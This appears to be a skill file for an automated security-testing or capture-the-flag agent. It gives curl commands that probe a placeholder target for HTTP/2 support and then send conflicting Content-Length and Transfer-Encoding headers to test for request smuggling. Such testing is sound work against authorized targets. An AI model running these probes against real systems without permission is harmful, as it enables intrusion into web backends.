---
id: gap-web-http2-smuggling
name: HTTP/2 request smuggling
description: Probe HTTP/2 downgrade and header-injection behavior against an authorized target.
category: web
triggers: [http2, h2, request smuggling, downgrade]
tools: [curl, python3]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 82
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-http-connection-request-smuggling-d53bcf]
references: [skill:web-category-overview, skill:challenge-http-connection-request-smuggling-d53bcf]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# HTTP/2 smuggling

## Steps

### 1. Check HTTP/2 support

```bash
curl -sS -I --http2 --max-time 10 "{target}" 2>/dev/null | head -20
curl -sS -I --http2-prior-knowledge --max-time 10 "{target}" 2>/dev/null | head -20
```

### 2. Send conflicting length headers over h2

```bash
curl -sS --http2 -D - --max-time 10 \
  -H 'Content-Length: 4' -H 'Transfer-Encoding: chunked' \
  --data-binary $'0\r\n\r\n' "{target}" -o /dev/null 2>/dev/null | head -20
```

## Expected

A 400/200 differential or a smuggled response from the backend.
